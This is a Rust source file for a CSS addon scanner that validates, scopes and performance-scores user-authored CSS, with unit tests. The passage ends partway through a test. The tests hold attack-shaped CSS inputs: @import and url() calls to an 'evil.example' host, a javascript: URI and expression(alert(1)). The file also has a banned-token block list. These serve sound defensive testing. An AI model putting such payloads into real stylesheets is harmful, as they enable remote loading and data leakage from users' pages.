//! CSS extension scanner — the author/serve-time sandbox for user-authored
//! CSS "addons".
//!
//! The browser owns the CSS engine, so a *runtime* sandbox is impossible. The
//! only enforceable boundary is to validate and scope the CSS **before it is
//! ever served**. [`scan`] is that boundary: a single pass that
//!
//! 1. **hard-rejects** unsafe constructs (`@import`, external `url()`,
//!    `expression()`, exfiltration via `content`/`attr()`, selectors that
//!    escape the slot, fixed-position clickjacking overlays),
//! 2. **scopes** every selector beneath the slot container and namespaces
//!    `@keyframes` so addons cannot reach the CMS or collide, and
//! 3. **scores** performance, flagging layout-thrashing animations and heavy
//!    filters.
//!
//! It runs on save (the author sees the lint + perf report) and is enforced on
//! serve (validated/scoped CSS is cached). See
//! `docs/superpowers/specs/2026-06-01-css-extensions-design.md`.
//!
//! Defence in depth: because a third-party parser may disagree with a browser
//! about edge-case syntax (a classic sanitiser-bypass vector), the final
//! serialized output is also token-scanned for known-dangerous substrings and
//! dropped on any hit — see [`belt_and_suspenders`].

use std::convert::Infallible;
use std::sync::{Arc, RwLock};

use lightningcss::error::{Error as LcssError, ParserError};
use lightningcss::properties::effects::{Filter, FilterList};
use lightningcss::properties::position::Position;
use lightningcss::properties::Property;
use lightningcss::rules::keyframes::KeyframesName;
use lightningcss::rules::{CssRule, CssRuleList};
use lightningcss::selector::{Combinator, Component, Selector};
use lightningcss::stylesheet::{ParserOptions, PrinterOptions, StyleSheet};
use lightningcss::values::ident::CustomIdent;
use lightningcss::values::image::Image;
use lightningcss::values::url::Url;
use lightningcss::visit_types;
use lightningcss::visitor::{Visit, Visitor, VisitTypes};

/// Why a finding was raised.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Severity {
    /// Security violation or a hard performance cap — the CSS is rejected and
    /// never served.
    Reject,
    /// Performance advisory — surfaced to the author, does not block serving.
    Warn,
}

/// A single scanner finding: one rule firing on one construct.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub severity: Severity,
    /// Stable, machine-readable rule id, e.g. `"no-import"`, `"external-url"`.
    pub rule: &'static str,
    /// Human-readable explanation for the author's lint report.
    pub message: String,
}

impl Finding {
    pub(crate) fn reject(rule: &'static str, message: impl Into<String>) -> Self {
        Self { severity: Severity::Reject, rule, message: message.into() }
    }

    #[allow(dead_code)]
    pub(crate) fn warn(rule: &'static str, message: impl Into<String>) -> Self {
        Self { severity: Severity::Warn, rule, message: message.into() }
    }
}

/// Context for one scan: which slot the addon targets.
#[derive(Debug, Clone)]
pub struct ScanContext {
    /// CSS selector of the slot container that scoped CSS is bound under, e.g.
    /// `".sakka-slot-card"`. Every authored selector is rewritten to live
    /// beneath this container, and none may escape it.
    pub scope_selector: String,
    /// Stable addon id, used to namespace `@keyframes` (and their `animation`
    /// references) so two addons' animations cannot collide.
    pub addon_id: String,
}

/// Outcome of a scan.
#[derive(Debug, Clone)]
pub struct ScanResult {
    /// Validated + scoped CSS, ready to serve. `None` if and only if
    /// [`ScanResult::rejected`] is `true`.
    pub scoped_css: Option<String>,
    /// Every rule that fired — both `Reject` and `Warn`.
    pub findings: Vec<Finding>,
    /// `true` when at least one `Reject` finding fired.
    pub rejected: bool,
}

impl ScanResult {
    /// A rejection carrying the findings that caused it; no CSS is emitted.
    pub(crate) fn rejected(findings: Vec<Finding>) -> Self {
        Self { scoped_css: None, findings, rejected: true }
    }

    /// True if any finding is a `Reject`.
    pub fn has_rejection(&self) -> bool {
        self.findings.iter().any(|f| f.severity == Severity::Reject)
    }
}

/// Parser options used everywhere in the scanner.
///
/// `error_recovery` stays at its default (`false`) so that malformed CSS is a
/// hard parse error rather than being silently recovered — we never want to
/// serve CSS we could not fully understand.
fn parser_options<'a>() -> ParserOptions<'a, 'a> {
    ParserOptions::default()
}

/// Minified CSS plus every parse diagnostic recovered along the way.
#[derive(Debug, Clone)]
pub struct MinifyResult {
    /// The minified stylesheet (or the input unchanged when it could not be
    /// parsed at all — the build must not brick on one bad file).
    pub css: String,
    /// Parser diagnostics recovered during parsing. Each one names a construct
    /// a browser would ALSO discard silently — an early-terminated comment, a
    /// selector typo, an unparseable rule. Empty for clean CSS. Callers should
    /// surface these: shipping CSS that parses with warnings means shipping
    /// rules that never apply.
    pub warnings: Vec<String>,
}

/// Minify trusted (first-party / theme) CSS through a real parser.
///
/// Unlike a textual comment-stripper, parsing catches the malformed-input
/// class where the source LOOKS fine but a browser drops rules — e.g. a
/// comment whose text contains `*/`, which terminates it early and glues the
/// leftover prose onto the next selector. The parse recovers like a browser
/// (invalid constructs are dropped, not served mangled) and reports each
/// recovery as a warning.
pub fn minify(css: &str) -> MinifyResult {
    let recovered: Arc<RwLock<Vec<LcssError<ParserError>>>> = Arc::new(RwLock::new(Vec::new()));
    let options = ParserOptions {
        // Recover like a browser: invalid constructs are dropped (never served
        // mangled), and each recovery is reported below.
        error_recovery: true,
        warnings: Some(Arc::clone(&recovered)),
        ..ParserOptions::default()
    };
    let Ok(sheet) = StyleSheet::parse(css, options) else {
        return MinifyResult {
            css: css.to_string(),
            warnings: vec!["CSS failed to parse; file left unminified".into()],
        };
    };
    let mut warnings: Vec<String> = recovered
        .read()
        .map(|w| w.iter().map(format_parse_warning).collect())
        .unwrap_or_default();
    match sheet.to_css(PrinterOptions { minify: true, ..PrinterOptions::default() }) {
        // A non-empty input minifying to nothing means recovery dropped
        // EVERYTHING — keep the source (browser recovery may disagree with
        // ours in edge cases; never destroy a file on a parse disagreement).
        Ok(out) if out.code.trim().is_empty() && !css.trim().is_empty() => {
            warnings.push("recovery dropped every rule; file left unminified".into());
            MinifyResult { css: css.to_string(), warnings }
        }
        Ok(out) => MinifyResult { css: out.code, warnings },
        Err(e) => {
            warnings.push(format!("serialize failed ({e}); file left unminified"));
            MinifyResult { css: css.to_string(), warnings }
        }
    }
}

/// One recovered parse diagnostic as `line:column: message` (1-based line).
fn format_parse_warning(e: &LcssError<ParserError<'_>>) -> String {
    match &e.loc {
        Some(loc) => format!("{}:{}: {}", loc.line + 1, loc.column, e.kind),
        None => e.kind.to_string(),
    }
}

/// Scan, validate, scope, and score one block of authored extension CSS.
///
/// Returns the scoped CSS on success, or a rejection with the findings that
/// blocked it. Performance advisories (`Warn`) are returned alongside a
/// successful result.
pub fn scan(css: &str, ctx: &ScanContext) -> ScanResult {
    // Parse. A parse failure is itself a rejection: if we cannot fully model
    // the CSS we cannot guarantee anything about it, so we refuse to serve it.
    let mut stylesheet = match StyleSheet::parse(css, parser_options()) {
        Ok(s) => s,
        Err(e) => {
            return ScanResult::rejected(vec![Finding::reject(
                "parse-error",
                format!("CSS failed to parse: {e:?}"),
            )]);
        }
    };

    // Security pass: hard-reject unsafe constructs before anything is emitted.
    // The visitor is infallible — it accumulates findings rather than erroring —
    // so the traversal itself never fails.
    let mut security = SecurityVisitor { findings: Vec::new() };
    let _ = stylesheet.visit(&mut security);
    if security.findings.iter().any(|f| f.severity == Severity::Reject) {
        return ScanResult::rejected(security.findings);
    }

    // Containment: a top-level `& ~ x` / `& + x` resolves — once scope-wrapped as
    // `.slot { … }` — to a SIBLING of the slot container, matching page chrome and
    // other cards OUTSIDE the slot. Reject before scoping. Descendant/child
    // nesting (`& .x`, `& > .x`) stays contained and is allowed; nested rules are
    // resolved relative to an element already inside the slot, so only top-level
    // selectors can reach out this way.
    if let Some(finding) = check_sibling_escape(&stylesheet) {
        return ScanResult::rejected(vec![finding]);
    }

    // Perf pass: count volume for the hard cap (one addon must not ship a
    // selector/declaration monster that bloats every page it appears on), and
    // collect advisory warnings about page-performance footguns.
    let mut perf = PerfVisitor::default();
    let _ = stylesheet.visit(&mut perf);
    if perf.selectors > MAX_SELECTORS || perf.declarations > MAX_DECLARATIONS {
        return ScanResult::rejected(vec![Finding::reject(
            "volume-cap",
            format!(
                "addon CSS is too large ({} selectors, {} declarations; limits are \
                 {MAX_SELECTORS} / {MAX_DECLARATIONS})",
                perf.selectors, perf.declarations,
            ),
        )]);
    }
    let warnings = perf.warnings;

    // Scope pass: bind every selector beneath the slot container so the addon
    // cannot reach the CMS or any content outside its slot.
    let scoped = match scope_stylesheet(&mut stylesheet, ctx) {
        Ok(css) => css,
        Err(e) => return ScanResult::rejected(vec![Finding::reject("scope-error", e)]),
    };

    // Defence in depth: even a fully-parsed, transformed sheet gets a final
    // substring sweep for known-dangerous tokens the typed pass might miss.
    if let Some(finding) = belt_and_suspenders(&scoped) {
        return ScanResult::rejected(vec![finding]);
    }

    // Success — emit the scoped CSS along with any advisory performance warnings.
    ScanResult { scoped_css: Some(scoped), findings: warnings, rejected: false }
}

/// Bind every selector beneath `ctx.scope_selector` and lift `@keyframes` to the
/// top level (they define global names, not selectors).
///
/// The validated rules are split into keyframes and "body". The body is
/// re-emitted wrapped as `<scope> { … }`; CSS nesting resolves that to
/// `<scope> <selector>`, so no authored selector can match anything that is not
/// a descendant of the slot container — even `:root`/`html`/`body`/`*` become
/// inert or scoped. Keyframes are emitted unchanged at the top level (their
/// names are not yet namespaced — a follow-up; see the module TODO).
///
/// Refinement: the wrapped body keeps CSS-nesting syntax (resolved by every
/// 2023+ browser). Flattening to plain `<scope> <selector>` for maximum reach
/// is a `minify`-with-targets pass deferred to a later slice.
fn scope_stylesheet(stylesheet: &mut StyleSheet<'_, '_>, ctx: &ScanContext) -> Result<String, String> {
    // Namespace @keyframes (and the animation-name references to them) so two
    // addons can't collide on a shared name like `blink`.
    namespace_keyframes(stylesheet, ctx);

    let rules = std::mem::take(&mut stylesheet.rules.0);
    let (keyframes, body): (Vec<_>, Vec<_>) =
        rules.into_iter().partition(|r| matches!(r, CssRule::Keyframes(_)));

    let body_css = serialize_rules(body)?;
    let keyframes_css = serialize_rules(keyframes)?;

    let scoped_body = if body_css.trim().is_empty() {
        String::new()
    } else {
        let wrapped = format!("{} {{\n{}\n}}", ctx.scope_selector, body_css);
        let sheet = StyleSheet::parse(&wrapped, ParserOptions::default())
            .map_err(|e| format!("re-parse of scoped body failed: {e:?}"))?;
        sheet
            .to_css(PrinterOptions::default())
            .map_err(|e| format!("serialize of scoped body failed: {e:?}"))?
            .code
    };

    Ok(match (keyframes_css.trim().is_empty(), scoped_body.is_empty()) {
        (true, _) => scoped_body,
        (false, true) => keyframes_css,
        (false, false) => format!("{keyframes_css}\n{scoped_body}"),
    })
}

/// Rename every `@keyframes` this addon defines to `<addon_id>-<name>`, and
/// rewrite the `animation-name` references that point at them — so two addons
/// (or an addon and its theme) can't collide on a shared name. References to
/// keyframes the addon does *not* define (e.g. a theme animation) are left
/// untouched.
fn namespace_keyframes(stylesheet: &mut StyleSheet<'_, '_>, ctx: &ScanContext) {
    let prefix = format!("{}-", ctx.addon_id);

    // Rename the definitions directly (the ident-form names) and remember the
    // originals so we can rewrite references to exactly those.
    let mut original_names: std::collections::HashSet<String> = Default::default();
    for rule in &mut stylesheet.rules.0 {
        if let CssRule::Keyframes(kf) = rule {
            if let KeyframesName::Ident(ident) = &mut kf.name {
                let original = ident.0.as_ref().to_string();
                ident.0 = format!("{prefix}{original}").into();
                original_names.insert(original);
            }
        }
    }
    if original_names.is_empty() {
        return;
    }

    // Rewrite references. The definitions were already renamed above, so their
    // (now-prefixed) idents no longer match `original_names` and won't double-
    // prefix; only the still-original `animation-name` references are rewritten.
    let mut namer = KeyframeNamespacer { original_names, prefix };
    let _ = stylesheet.visit(&mut namer);
}

/// Rewrites `animation-name` references (custom-ident form) that match a name
/// the addon defines, to the namespaced form.
struct KeyframeNamespacer {
    original_names: std::collections::HashSet<String>,
    prefix: String,
}

impl<'i> Visitor<'i> for KeyframeNamespacer {
    type Error = Infallible;

    fn visit_types(&self) -> VisitTypes {
        visit_types!(CUSTOM_IDENTS)
    }

    fn visit_custom_ident(&mut self, ident: &mut CustomIdent) -> Result<(), Self::Error> {
        if self.original_names.contains(ident.0.as_ref()) {
            ident.0 = format!("{}{}", self.prefix, ident.0.as_ref()).into();
        }
        Ok(())
    }
}

/// Serialize an owned set of rules back to a CSS string.
fn serialize_rules(rules: Vec<CssRule<'_>>) -> Result<String, String> {
    let sheet = StyleSheet::new(Vec::new(), CssRuleList(rules), ParserOptions::default());
    sheet
        .to_css(PrinterOptions::default())
        .map(|r| r.code)
        .map_err(|e| format!("serialize failed: {e:?}"))
}

/// Traverses the parsed stylesheet and records a `Reject` [`Finding`] for every
/// construct that can breach the slot boundary or exfiltrate data: `@import`,
/// `@font-face`, and any external `url()` (wherever it appears — `background`,
/// `src`, `cursor`, `content`, `mask`, …).
///
/// A pure detector: it never mutates the AST and never errors; findings
/// accumulate in `self`.
struct SecurityVisitor {
    findings: Vec<Finding>,
}

impl<'i> Visitor<'i> for SecurityVisitor {
    type Error = Infallible;

    fn visit_types(&self) -> VisitTypes {
        // IMAGES is required so `visit_image` fires: lightningcss marks the
        // `image-set()` option image `#[skip_type]`, so without a manual walk the
        // derived visitor never reaches a url() nested inside `image-set()`.
        visit_types!(RULES | URLS | PROPERTIES | IMAGES)
    }

    fn visit_rule(&mut self, rule: &mut CssRule<'i>) -> Result<(), Self::Error> {
        match rule {
            CssRule::Import(_) => self.findings.push(Finding::reject(
                "no-import",
                "@import is not allowed (loads a remote stylesheet and enables blind \
                 exfiltration)",
            )),
            CssRule::FontFace(_) => self.findings.push(Finding::reject(
                "no-font-face",
                "@font-face is not allowed; use the theme's fonts (a remote font `src` can \
                 leak text character by character)",
            )),
            // A string-named `@keyframes "name"` (KeyframesName::Custom) is
            // document-global and cannot be namespaced per addon — the string
            // reference form (`AnimationName::String`) is not reachable through
            // the custom-ident rewrite path — so it collides with a theme's or
            // another addon's animation of the same name. Fail closed.
            CssRule::Keyframes(kf) if matches!(kf.name, KeyframesName::Custom(_)) => {
                self.findings.push(Finding::reject(
                    "string-keyframes",
                    "string-named @keyframes (`@keyframes \"name\"`) are not allowed; they are \
                     document-global and cannot be namespaced per addon — use an identifier name",
                ))
            }
            _ => {}
        }
        // Descend so urls / rules nested inside @media / @supports are checked too.
        rule.visit_children(self)
    }

    fn visit_property(&mut self, property: &mut Property<'i>) -> Result<(), Self::Error> {
        if let Property::Position(pos) = property {
            if matches!(pos, Position::Fixed | Position::Sticky(_)) {
                self.findings.push(Finding::reject(
                    "fixed-position",
                    "position: fixed / sticky is not allowed; it escapes the slot's visual \
                     bounds and enables full-page clickjacking overlays",
                ));
            }
        }
        // MUST descend: urls live inside properties, and skipping visit_children
        // here would blind `visit_url` to e.g. `background: url(...)`.
        property.visit_children(self)
    }

    fn visit_url(&mut self, url: &mut Url<'i>) -> Result<(), Self::Error> {
        let target = url.url.as_ref();
        if is_external_url(target) {
            self.findings.push(Finding::reject(
                "external-url",
                format!("external url() is not allowed: `{target}`"),
            ));
        }
        Ok(())
    }

    fn visit_image(&mut self, image: &mut Image<'i>) -> Result<(), Self::Error> {
        // `image-set()` (and `-webkit-image-set()`, which lightningcss normalizes
        // to the same `Image::ImageSet`) hides its url in an `ImageSetOption`
        // whose `image` field is `#[skip_type]`: the derived walker's
        // `visit_children` early-returns because `ImageSet`'s child types don't
        // advertise URLS/IMAGES, so `visit_url` never runs on it. Walk the options
        // manually — routing each through this same method so nested gradients /
        // image-sets and the bare-string url form are all checked — and every
        // url() reaches `visit_url` / `is_external_url`.
        if let Image::ImageSet(set) = image {
            for option in &mut set.options {
                self.visit_image(&mut option.image)?;
            }
            Ok(())
        } else {
            // Preserve the default descent for url()/gradient/none so their nested
            // url()s stay covered exactly as before.
            image.visit_children(self)
        }
    }
}

/// True when a `url()` value points outside the addon's own (same-origin)
/// assets. This is a strict **allow-list**: the only permitted forms are a
/// self-contained `data:` URI and a scheme-less same-origin relative reference
/// (`a/b.png`, `./x`, `../y`, `x.png?v=2#frag`, a pure `#frag`/`?q`). Everything
/// else is external and rejected — any explicit scheme (`http:`, `https:`,
/// `ftp:`, `file:`, `javascript:`, `blob:`, … case-insensitive) and any
/// protocol-relative `//host` prefix (which borrows the page scheme to reach an
/// external origin). Failing closed here — rather than trying to enumerate the
/// dangerous schemes — is what keeps novel/obscure schemes from slipping past.
fn is_external_url(raw: &str) -> bool {
    let u = raw.trim();
    // Empty (resolves to the current document) — same-origin.
    if u.is_empty() {
        return false;
    }
    // Protocol-relative (`//host/path`) inherits the page scheme to reach an
    // external origin — always external.
    if u.starts_with("//") {
        return true;
    }
    // Look for a leading RFC-3986 scheme: an ASCII letter followed by
    // letters/digits/`+`/`-`/`.`, terminated by `:` before any `/`, `?`, or `#`.
    // `data:` is the sole permitted scheme; every other scheme is external. A
    // value with no such scheme is a relative reference and stays same-origin.
    let bytes = u.as_bytes();
    if bytes[0].is_ascii_alphabetic() {
        for (i, &b) in bytes.iter().enumerate() {
            match b {
                b':' => return !u[..i].eq_ignore_ascii_case("data"),
                // A path/query/fragment delimiter before any colon means there is
                // no scheme — the value is relative.
                b'/' | b'?' | b'#' => break,
                c if c.is_ascii_alphanumeric() || matches!(c, b'+' | b'-' | b'.') => {}
                // Any other byte before a colon cannot be part of a scheme.
                _ => break,
            }
        }
    }
    false
}

/// Reject a sheet whose top-level selector escapes the slot via a leading
/// sibling combinator. After scope-wrapping (`.slot { … }`), a top-level
/// `& ~ .x` / `& + .x` resolves to `.slot ~ .x` — a SIBLING of the slot
/// container, matching elements OUTSIDE the slot (other cards, page chrome).
/// Only top-level style rules are inspected; a nested `& ~ .x` resolves `&`
/// relative to an element already inside the slot, so its siblings stay in-slot.
fn check_sibling_escape(stylesheet: &StyleSheet<'_, '_>) -> Option<Finding> {
    // A style rule reachable from the sheet root through only conditional group
    // rules (`@media`/`@supports`/`@container`/`@layer`) has its `&` bound to the
    // slot container, so a leading-`&` sibling combinator there escapes exactly
    // like one at the very top level. A rule nested inside another *style* rule
    // resolves `&` to an element already in-slot, so it stays contained — we do
    // not descend into those.
    fn rules_escape<'i, T>(rules: &[CssRule<'i, T>]) -> bool {
        rules.iter().any(|rule| match rule {
            CssRule::Style(style) => style.selectors.0.iter().any(selector_escapes_via_sibling),
            CssRule::Media(r) => rules_escape(&r.rules.0),
            CssRule::Supports(r) => rules_escape(&r.rules.0),
            CssRule::Container(r) => rules_escape(&r.rules.0),
            CssRule::LayerBlock(r) => rules_escape(&r.rules.0),
            _ => false,
        })
    }
    rules_escape(&stylesheet.rules.0).then(|| {
        Finding::reject(
            "selector-escape",
            "selector escapes the slot: a `&` anchored to a sibling combinator (`~` / `+`) \
             — including inside `@media`/`@supports`/`@container`/`@layer` or a \
             `:is()`/`:where()`/`:not()` — matches elements outside the slot container",
        )
    })
}

/// True when a selector's leftmost compound is anchored on the nesting selector
/// `&` and its first combinator is a sibling combinator (`~` / `+`). Such a
/// selector, once wrapped under the slot, matches the slot's *siblings* rather
/// than its descendants. Child (`>`) and descendant (space) combinators stay
/// contained (return false), as do selectors whose leftmost compound has no `&`
/// (those wrap to `.slot <selector>`, a descendant). Uses the parsed selector
/// components in source order, not string matching.
fn selector_escapes_via_sibling(selector: &Selector<'_>) -> bool {
    let mut nesting_in_first_compound = false;
    for component in selector.iter_raw_parse_order_from(0) {
        match component {
            Component::Nesting => nesting_in_first_compound = true,
            // The first combinator ends the leftmost compound — decide here so a
            // compound anchor like `&.foo ~ .x` is caught, while `& > .x` / `& .x`
            // (child/descendant) and later combinators are treated as contained.
            Component::Combinator(c) => {
                return nesting_in_first_compound
                    && matches!(c, Combinator::NextSibling | Combinator::LaterSibling);
            }
            // A slot-bound `&` hidden inside a logical pseudo-class escapes the same
            // way: `:is(& ~ .x)` resolves to `:is(.slot ~ .x)`, matching the slot's
            // siblings. Recurse into the inner selector lists; the same
            // first-combinator rule applies there, so a sibling *after* a descent
            // (`:is(& .a ~ .b)`) correctly stays contained. Only pseudos in the
            // leftmost compound are reached — one after a combinator has already
            // returned above.
            Component::Is(list) | Component::Where(list) | Component::Negation(list) => {
                if list.iter().any(selector_escapes_via_sibling) {
                    return true;
                }
            }
            _ => {}
        }
    }
    false
}

/// Maximum number of selectors a single addon stylesheet may contain.
const MAX_SELECTORS: usize = 500;
/// Maximum number of declarations a single addon stylesheet may contain.
const MAX_DECLARATIONS: usize = 2000;

/// Single perf pass: counts selectors/declarations for the volume cap (a hard
/// reject) and collects advisory `Warn` findings for patterns that hurt page
/// performance — layout-thrashing animations, GPU-heavy filters, and
/// `will-change` overuse. A pure analyser: never mutates, never errors.
#[derive(Default)]
struct PerfVisitor {
    selectors: usize,
    declarations: usize,
    warnings: Vec<Finding>,
}

impl<'i> Visitor<'i> for PerfVisitor {
    type Error = Infallible;

    fn visit_types(&self) -> VisitTypes {
        visit_types!(RULES | SELECTORS | PROPERTIES)
    }

    fn visit_selector(&mut self, _selector: &mut Selector<'i>) -> Result<(), Self::Error> {
        self.selectors += 1;
        Ok(())
    }

    fn visit_property(&mut self, property: &mut Property<'i>) -> Result<(), Self::Error> {
        self.declarations += 1;

        // Value-aware advisories: only the *expensive* shapes warn, so a single
        // modest shadow or a cheap colour filter stays silent.
        match property {
            // `filter: blur()` / `drop-shadow()` force a GPU compositing layer
            // repainted each frame; brightness/contrast/saturate/etc. are cheap.
            Property::Filter(FilterList::Filters(filters), _) => {
                if filters
                    .iter()
                    .any(|f| matches!(f, Filter::Blur(_) | Filter::DropShadow(_)))
                {
                    self.warnings.push(Finding::warn(
                        "heavy-filter",
                        "filter: blur()/drop-shadow() forces a GPU compositing layer that is \
                         repainted every frame; use sparingly",
                    ));
                }
            }
            // Several stacked shadows repaint together on scroll/resize. A
            // single shadow — the common case — is fine.
            Property::BoxShadow(shadows, _) if shadows.len() >= 3 => {
                self.warnings.push(Finding::warn(
                    "many-shadows",
                    format!(
                        "{} stacked box-shadows repaint together on every scroll/resize; \
                         use fewer layers or bake the effect into an image",
                        shadows.len()
                    ),
                ));
            }
            _ => {}
        }

        // Name-based advisories for always-heavy properties.
        match property.property_id().name() {
            "backdrop-filter" | "-webkit-backdrop-filter" => self.warnings.push(Finding::warn(
                "heavy-filter",
                "backdrop-filter repaints a blurred copy of everything behind the element \
                 every frame; use sparingly",
            )),
            "will-change" => self.warnings.push(Finding::warn(
                "will-change",
                "will-change permanently reserves compositor memory; drop it unless an \
                 animation actually needs the hint",
            )),
            _ => {}
        }
        Ok(())
    }

    fn visit_rule(&mut self, rule: &mut CssRule<'i>) -> Result<(), Self::Error> {
        if let CssRule::Keyframes(kf) = rule {
            let mut layout_props: std::collections::BTreeSet<String> = Default::default();
            for keyframe in &kf.keyframes {
                for prop in keyframe
                    .declarations
                    .declarations
                    .iter()
                    .chain(keyframe.declarations.important_declarations.iter())
                {
                    let pid = prop.property_id();
                    let name = pid.name();
                    if is_layout_animated_prop(name) {
                        layout_props.insert(name.to_string());
                    }
                }
            }
            if !layout_props.is_empty() {
                let list = layout_props.into_iter().collect::<Vec<_>>().join(", ");
                self.warnings.push(Finding::warn(
                    "layout-animation",
                    format!(
                        "@keyframes animates layout-triggering properties ({list}); animate \
                         transform/opacity instead for jank-free, compositor-only motion"
                    ),
                ));
            }
        }
        // Descend so nested rules / selectors / declarations are counted too.
        rule.visit_children(self)
    }
}

/// True for properties whose animation forces layout (reflow) every frame, as
/// opposed to compositor-only `transform`/`opacity`.
fn is_layout_animated_prop(name: &str) -> bool {
    matches!(
        name,
        "width" | "height" | "min-width" | "max-width" | "min-height" | "max-height"
            | "top" | "right" | "bottom" | "left" | "inset"
            | "margin" | "margin-top" | "margin-right" | "margin-bottom" | "margin-left"
            | "padding" | "padding-top" | "padding-right" | "padding-bottom" | "padding-left"
            | "border-width" | "border-top-width" | "border-right-width"
            | "border-bottom-width" | "border-left-width"
            | "font-size" | "line-height" | "flex-basis" | "gap"
    )
}

/// Final substring sweep over the *serialized* output. The typed AST pass is
/// the real guard; this catches anything that survives re-serialization (parser
/// differentials, novel syntax) and is intentionally crude and conservative.
fn belt_and_suspenders(serialized: &str) -> Option<Finding> {
    let haystack = serialized.to_ascii_lowercase();
    const BANNED: &[(&str, &str)] = &[
        ("@import", "no-import"),
        ("expression(", "no-expression"),
        ("javascript:", "no-javascript-uri"),
        ("url(http", "external-url"),
        ("@font-face", "no-font-face"),
    ];
    for (needle, rule) in BANNED {
        if haystack.contains(needle) {
            return Some(Finding::reject(
                rule,
                format!("serialized output contains banned token `{needle}`"),
            ));
        }
    }
    None
}

#[cfg(test)]
mod minify_tests {
    use super::*;

    #[test]
    fn minify_strips_comments_and_whitespace() {
        let r = minify("/* reset */\nbody {\n    margin:  0;\n}\n");
        assert!(!r.css.contains("/*"), "comments stripped: {}", r.css);
        assert!(r.css.contains("body{margin:0"), "minified form: {}", r.css);
        assert!(r.warnings.is_empty(), "clean css has no warnings: {:?}", r.warnings);
    }

    #[test]
    fn minify_preserves_string_contents() {
        let r = minify(r#"a::after { content: "/* not a comment */"; }"#);
        assert!(r.css.contains("/* not a comment */"), "string kept verbatim: {}", r.css);
        assert!(!r.css.contains("a::after {"), "still minified: {}", r.css);
    }

    #[test]
    fn minify_reports_early_terminated_comment() {
        // The archcard bug class: `*/` inside the comment TEXT closes it early;
        // the leftover prose merges into the next selector and every browser
        // drops the whole rule. A textual minifier ships the mangled bytes
        // silently — the parser must (a) warn, and (b) not emit the garbage.
        let css = "/* same as the .term-*/.ed-*/.codex-* partials. */\n\
                   .space-card[data-archetype] { container-type: inline-size; }\n\
                   .after { color: red; }";
        let r = minify(css);
        assert!(
            !r.warnings.is_empty(),
            "early-terminated comment must surface a parse warning: {}",
            r.css,
        );
        assert!(
            !r.css.contains(".ed-*/"),
            "the mangled comment remainder must not be served: {}",
            r.css,
        );
        // Recovery resynchronises after the swallowed rule: later rules survive.
        assert!(r.css.contains(".after"), "recovery keeps later rules: {}", r.css);
    }

    #[test]
    fn minify_preserves_modern_theme_syntax() {
        // The constructs vanilla-base actually uses — layers, container queries,
        // color-mix, custom properties, vendor prefixes — must round-trip.
        let css = "@layer theme { :root { --accent: #2563eb; } }\n\
                   @container archcard (max-width: 250px) { .a { gap: 0; } }\n\
                   .b { background: color-mix(in srgb, var(--accent) 16%, transparent); }\n\
                   .c { -webkit-backdrop-filter: blur(4px); backdrop-filter: blur(4px); }";
        let r = minify(css);
        assert!(r.warnings.is_empty(), "modern syntax parses clean: {:?}", r.warnings);
        for needle in ["@layer", "@container", "color-mix", "-webkit-backdrop-filter"] {
            assert!(r.css.contains(needle), "`{needle}` survives minification: {}", r.css);
        }
    }

    #[test]
    fn minify_unparseable_input_falls_back_to_source() {
        // Total garbage: the build must not brick and must not lose the file —
        // ship the input unchanged, but say so.
        let css = "@media { this is not css at all {{{";
        let r = minify(css);
        assert!(!r.warnings.is_empty(), "garbage must warn");
        assert!(!r.css.is_empty(), "output never empties a file silently");
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ctx() -> ScanContext {
        ScanContext {
            scope_selector: ".sakka-slot-card".into(),
            addon_id: "test-addon".into(),
        }
    }

    #[test]
    fn parses_and_serializes_valid_css() {
        let r = scan(".chrome { color: red; padding: 4px; }", &ctx());
        assert!(!r.rejected, "valid CSS must not be rejected: {:?}", r.findings);
        let css = r.scoped_css.expect("scoped css present on success");
        assert!(css.contains("color"), "declarations retained: {css}");
    }

    #[test]
    fn belt_and_suspenders_catches_raw_import() {
        // Direct unit check of the final sweep, independent of the typed pass.
        assert_eq!(
            belt_and_suspenders("@import url('evil.css');").map(|f| f.rule),
            Some("no-import"),
        );
        assert!(belt_and_suspenders(".ok { color: red }").is_none());
    }

    // ── Security reject corpus ─────────────────────────────────────────────────

    /// Reject rule ids that fired on a scan.
    fn reject_rules(r: &ScanResult) -> Vec<&str> {
        r.findings
            .iter()
            .filter(|f| f.severity == Severity::Reject)
            .map(|f| f.rule)
            .collect()
    }

    #[test]
    fn rejects_import() {
        let r = scan("@import url('https://evil.example/x.css');", &ctx());
        assert!(r.rejected, "{:?}", r.findings);
        assert!(reject_rules(&r).contains(&"no-import"), "{:?}", r.findings);
        assert!(r.scoped_css.is_none(), "rejected scans emit no css");
    }

    #[test]
    fn rejects_external_url_in_background() {
        let r = scan(".a { background: url('https://evil.example/x.png'); }", &ctx());
        assert!(reject_rules(&r).contains(&"external-url"), "{:?}", r.findings);
    }

    #[test]
    fn rejects_external_url_in_cursor() {
        let r = scan(".a { cursor: url('https://evil.example/x.cur'), auto; }", &ctx());
        assert!(reject_rules(&r).contains(&"external-url"), "{:?}", r.findings);
    }

    #[test]
    fn rejects_protocol_relative_url() {
        let r = scan(".a { background: url('//evil.example/x.png'); }", &ctx());
        assert!(reject_rules(&r).contains(&"external-url"), "{:?}", r.findings);
    }

    #[test]
    fn rejects_font_face() {
        let r = scan("@font-face { font-family: x; src: url('y.woff2'); }", &ctx());
        assert!(reject_rules(&r).contains(&"no-font-face"), "{:?}", r.findings);
    }

    #[test]
    fn rejects_javascript_uri_in_url() {
        let r = scan(".a { background: url('javascript:alert(1)'); }", &ctx());
        assert!(r.rejected, "{:?}", r.findings);
    }

    #[test]
    fn rejects_external_url_nested_in_media() {
        // Proves the visitor descends into nested at-rules.
        let r = scan(
            "@media (min-width: 100px) { .a { background: url('http://x/y.png'); } }",
            &ctx(),
        );
        assert!(reject_rules(&r).contains(&"external-url"), "nested descent: {:?}", r.findings);
    }

    #[test]
    fn expression_never_reaches_output() {
        // `expression()` is invalid modern CSS. Whether lightningcss drops it
        // during parsing or keeps it as an unparsed value, it must never reach
        // the browser — either rejected, or stripped from the output.
        let r = scan(".a { width: expression(alert(1)); }", &ctx());
        let out = r.scoped_css.clone().unwrap_or_default();
        assert!(
            r.rejected || !out.to_ascii_lowercase().contains("expression("),
            "expression leaked: out={out:?} findings={:?}",
            r.findings,
        );
    }

    // ── Allow corpus (safe CSS must pass) ──────────────────────────────────────

    #[test]
    fn allows_relative_url() {
        let r = scan(".a { background: url('textures/grain.png'); }", &ctx());
